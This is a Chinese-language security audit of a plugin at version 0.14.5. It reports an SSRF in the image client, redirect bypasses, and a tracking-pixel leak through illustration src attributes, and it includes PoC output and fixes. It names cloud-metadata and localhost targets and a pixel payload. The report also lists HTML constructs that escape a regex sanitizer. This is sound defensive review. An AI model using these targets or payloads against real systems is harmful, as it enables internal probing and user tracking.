# 独立复审报告：安全面与盲区（v0.14.5）

> **修复状态（v0.14.6）**：P1、2.1、2.2、2.3、3.2 已修复并有回归（`npm run test:image`，28 项断言）；`architecture.md` 两语言已对齐。3.1（白名单消毒）与 3.3 留待 minor。`reports/poc/ssrf-url-return.mjs` 是修复前的复现脚本，现已不可直接运行（`image-client.ts` 新增了对 `provider.ts` 的引用），请以 `test/image-client-url-policy.mjs` 为准。

- 审核对象：`C:\Users\Admin\Desktop\dsh\dsh-xxzztai-main0.6`（`package.json` v0.14.5）
- 审核方式：本仓库已有 5 份扫描（API / 业务 / 运行时 / UI / 涌现），路由参数校验、乐观并发、SSE 取消链等已覆盖。本轮**不重复**那些范围，专门盯它们的盲区：出站请求（SSRF）、HTML 渲染（XSS / 外联）、密钥与路径、Agent 工具面、SQL 拼接、仓库卫生。**未修改任何源码**；只新增本报告与 `reports/poc/` 下的复现脚本。
- 结论口径：可被外部控制的输入 → 服务端行为 的信任边界问题 > 静默外联 > 一致性细节。

## 0. 实跑基线

| 命令 | 结果 |
| --- | --- |
| `npm run lint`（biome） | 431 文件，0 问题 |
| `npm run typecheck` | 通过 |
| `node scripts/build.mjs` | 通过（client 2.0 MB / host 3.3 MB） |
| `node scripts/check.mjs` | `check ok` |
| `node scripts/check-i18n.mjs` | 3620 键，missing 0 |
| `node scripts/smoke.mjs` | 通过（25 s，含备份 / 恢复 / 回滚 / epub / 统计） |
| `node test/qa-f1-f5-regression.mjs` | 151 / 151 |
| `node test/statistics-edge.mjs` | 46 / 46 |

环境：Windows，Node v22.23.2（满足 `engines >=22.19.0`）；本机无 git，未核对提交历史。基线是绿的——**下面 P1 落在现有测试完全打不到的地方：没有任何用例让图像服务返回 `url` 而不是 `b64_json`。**

## P1：图像服务回传 `url` 的二次 fetch 不受地址策略约束（已复现）

`src/xxzztai/lib/ai/image-client.ts:140-146`

项目对用户填写的 `baseUrl` 有一套明确的策略（`lib/ai/provider.ts:151-171`）：只收 http(s)、拒绝 `0.0.0.0` / `::`、拒绝 `169.254.0.0/16` 等链路本地地址、非内网必须 https。`architecture.md` 第六节也写明「图像生成……受同一条地址策略约束」。

但当图像服务按 `{ data: [{ url }] }` 返回时（代码注释自己说这是「多数中转」的返回格式），插件直接：

```ts
const url = new URL(data.url, baseUrl).toString();
const imageResponse = await fetch(url, { signal: AbortSignal.timeout(60_000) });
```

没有过 `baseUrlError`，没有限制 host 必须与 `baseUrl` 同源。后果：

1. 用户配置了一个第三方中转（哪怕是 https 的合规地址），中转可以返回 `http://169.254.169.254/latest/meta-data/...`、`http://127.0.0.1:<port>/...`，插件在本机替它发请求；
2. 拿回的字节会经 `writeIllustrationFile` 落盘、入库，并通过 `GET /api/illustrations/:id/image` 原样回显——不是盲 SSRF，**响应体可回取**；
3. 失败时错误文案带状态码（`下载生成图失败：${status}`），构成内网端口探测的 oracle。

**复现**：`node --experimental-strip-types reports/poc/ssrf-url-return.mjs`。脚本起两个本地服务，图像服务返回 `http://0.0.0.0:<port>/internal`（这是 `baseUrlError` 第 163 行明确拒绝的 host），结果：

```
baseUrlError(回拉地址) = Base URL 不能指向未指定地址
generateImageBase64 返回字节数 = 8
target 收到的请求 = [ 'GET /internal' ]
结论：策略拒绝的地址仍被 fetch —— 问题可复现
```

**修法**（`image-client.ts`）：

```ts
} else if (data.url) {
  const url = new URL(data.url, baseUrl);
  const policy = baseUrlError(url.toString());            // 复用同一套策略
  if (policy) throw new ImageApiError(`图像服务返回的图片地址不被接受：${policy}`);
  if (url.origin !== new URL(baseUrl).origin) throw new ImageApiError("图像服务返回了跨域图片地址，已拒绝下载");  // 二选一或两者都上
  const imageResponse = await fetch(url, { signal: AbortSignal.any([AbortSignal.timeout(60_000), ...(input.signal ? [input.signal] : [])]), redirect: "error" });
```

顺带：这条下载没有接 `input.signal`，用户关掉页面后 60 s 内的下载仍会跑完并落盘（SSE 路由已经做了 `linkedSignal`，这里漏了）。补一条 smoke：mock 图像服务返回 `url` 指向被策略拒绝的地址，断言抛错且 target 未收到请求。

## P2：三处会被作者感知、但不会丢数据的问题

### 2.1 所有出站 `fetch` 默认跟随重定向，`baseUrl` 策略可被 30x 绕过

`image-client.ts:78`、`provider.ts:327`、`provider.ts:790`

策略校验的是用户填的那个 URL；一个合规的 https 中转只要回 `302 Location: http://169.254.169.254/...`，Node `fetch`（默认 `redirect: "follow"`）就会跟过去，且 `Authorization: Bearer <key>` 在跨域重定向时会被 undici 剥掉，但**请求本身仍会发出**。与 P1 同族，修法相同：这些调用一律 `redirect: "manual"` 或 `"error"`（图像与模型 API 都没有合法的重定向场景）。

### 2.2 正文里的插图块会把 `src` 原样渲染 → 打开章节即静默外联

`src/xxzztai/lib/editor/illustration-node.ts:27, 46-55`

编辑器只用 StarterKit，`<a>` / `<img onerror>` / `<script>` 都会被 ProseMirror schema 过滤——这是正确的防线。但 `IllustrationImage` 是 schema 内的节点，`parseHTML` 会从 `<figure data-illustration-id="…"><img src="…">` 取 `src`，`renderHTML` 再原样输出。于是：

- 从**别人分享的备份**恢复，或 **AI 产出**（`schema.ts:31 proseHtml` 只转义 AI 的正文，但备份里的章节 HTML 是原样入库的）里带一个 `<figure data-illustration-id=""><img src="https://xxx/pixel?book=…"></figure>`，作者每次打开这一章，浏览器都会向那个地址发请求（IP / 时间 / 打开频率）。
- 这与「插件不上传书稿、不采集遥测」的承诺相悖，且用户界面上看只是一张破图。

**修法**：`renderHTML` 里只接受 `/xxzztai/api/illustrations/` 开头的 `src`，否则按 `illustrationId` 重算或置空；服务端 `toContentHtml` 同步加一条 `src` 白名单（见 3.1）。

### 2.3 图像客户端把底层 `error.message` 透传给界面

`image-client.ts:119`：`连不上图像服务：${error.message}`。`ECONNREFUSED 127.0.0.1:6379`、`getaddrinfo ENOTFOUND xxx` 这类原文会直接出现在 toast 与 `ai_logs.error` 里。已有 API 报告 #3 对 `providers/models`、`ai/pricing` 提过同一问题，这里是漏网的第三处。收敛成固定文案（「连不上图像服务，请检查 Base URL 与网络」），原文只进 `console.error`。

## P3：加固项

### 3.1 `toContentHtml` 是正则消毒，不该承担「最后一道防线」的角色

`app/api/_lib/text.ts:43-48`：删 `script|style|iframe|object|embed` 配对标签、删 `on\w+=` 属性。常见内联事件（含属性前有换行的写法，`\s` 覆盖换行）能挡住；挡不住的是：`<a href="javascript:…">`、`<form action>`、`<meta http-equiv=refresh>`、没有配对闭合的 `<script src=…>`（无闭合标签就不匹配）。**当前没有裸 HTML 渲染路径（全仓库 0 处 `dangerouslySetInnerHTML`），这些都会在 ProseMirror 解析时被丢弃，所以暂时无害**；但 `epub.ts` 已经自己写了一套白名单，说明作者知道正则不够。建议把 `toContentHtml` 换成白名单实现（只放行 TipTap schema 会产出的标签与属性），这样 txt 导入、备份恢复、章节 PATCH 三条入口就都有一致的边界，而不是依赖"客户端反正会再过一遍 ProseMirror"。

### 3.2 `marked` 是死依赖

`package.json` devDependencies 里有 `marked ^18.1.2`，全仓库（含 `scripts/`、`site/`）0 处 import。删掉，少一条供应链面。

### 3.3 `GET /api/system` 返回绝对 `dbPath`

`app/api/system/route.ts:16`。设置页要展示数据目录，这是有意的；只是提醒 `AGENTS.md` 5.3 写的是「不在 errors / logs / telemetry 里暴露绝对路径」，接口响应不在禁区内，但备份导出若日后把 `system` 信息带进去，注意别带上。

## 已核查、确认无问题

- **Agent 工具面**：`lib/ai/agent/tools.ts` 全部工具为 `search / read / delegate / propose_changes / prose / 整理类`，zod `strictObject` 严格校验，无 shell、无文件系统写、无 URL 抓取。`child_process` 全仓库仅 `open-folder.ts` 一处（`explorer/open/xdg-open <dataDir>`，参数来自配置而非请求）。
- **XSS 主路径**：无 `dangerouslySetInnerHTML` / `innerHTML`；编辑器 StarterKit-only，Link / Image 扩展未注册，未知标签与属性被 schema 丢弃；`textToInsertHtml`（客户端）与 `textToHtml` / `proseHtml`（服务端）均先转义。
- **SQL**：动态拼接只出现在 (a) 固定表名列表 `tables` 与 `PRAGMA table_info`，(b) 列名来自本机 schema，(c) `shared.ts:133` 的 `patch()` 列名来自白名单映射。用户输入一律走 `?` 绑定。FTS5 查询用短语引号并转义 `"`（`stats.ts:659`）。
- **路径**：插图读写全部 `path.basename`；备份内文件名正则 `^[A-Za-z0-9][A-Za-z0-9._-]{0,120}$` 且总量 24 MB 上限；`Content-Disposition` 走 ASCII 回退 + RFC 5987，无头注入。
- **密钥**：`providers` / `app_settings.image.apiKey` 出参掩码；备份默认剥 Key，`includesKeys` 需密码；恢复时按 `kind + base_url` 匹配回填本机 Key，不匹配就留空；`base_url` 入库前过 `baseUrlError`（`backup.ts:319`），老备份带明文 Key 会被判无效。日志只打 error 对象，不打请求头。
- **鉴权**：所有路由经 `handleHttp` → `connection.requestRejection`，非 GET 拒 `sec-fetch-site: cross-site`，`system` POST 另要 JSON content-type。
- **仓库卫生**：`.gitignore` 覆盖 `dist/`、`src/generated/`、`styles.generated.css`、`.tmp-*`、`*.log`、`test-results/`、`site-dist/`；根目录那堆 `npm-test-*.log` / `.tmp-proto` 都是本地残留，不会进库。`scripts/reinstall.mjs` 带暂存目录 + 旧版备份 + robocopy 退出码校验，不在 `files` 发布清单。

## 修复优先级

1. **本周**：P1（`url` 回拉过策略 + 同源 + `redirect: "error"` + 接 `input.signal`）与 2.1（三处 `fetch` 加 `redirect: "error"`）——一个补丁版本能一起收掉，并补 smoke 用例。
2. **下个 minor**：2.2（`src` 白名单）、2.3（错误文案收敛）、3.1（白名单消毒）、3.2（删 `marked`）。
3. 文档：`architecture.md` 第六节「受同一条地址策略约束」在 P1 修完之前与实现不符，建议先改成「配置地址受策略约束；服务端回传地址的下载在 0.14.x 前不受约束」，避免作者误以为已经安全。

## 未验证事项

- 没有在真实 DSH 实例里跑过（无 DSH 登录态）；P1 的 PoC 直接调用 `generateImageBase64`，走的就是路由里那一条调用链（`illustrations/generate/route.ts:63`），但 HTTP 层的端到端未测。
- `redirect` 行为按 undici 默认 `follow` 推断，没有起 302 服务实测（修法明确，风险低）。
- 本机无 git，未核对 `dist/` 是否与当前源码一致、以及 `.git` 里有没有误提交的大文件；`dist/client.js` 2.0 MB / `host.js` 3.3 MB 是本地构建产物，与 `npm run build` 输出一致。
- e2e（Playwright）未跑：`test-results/` 里三条 ui 用例目录是失败的遗留（有 `error-context.md`），未确认现在是否仍失败。
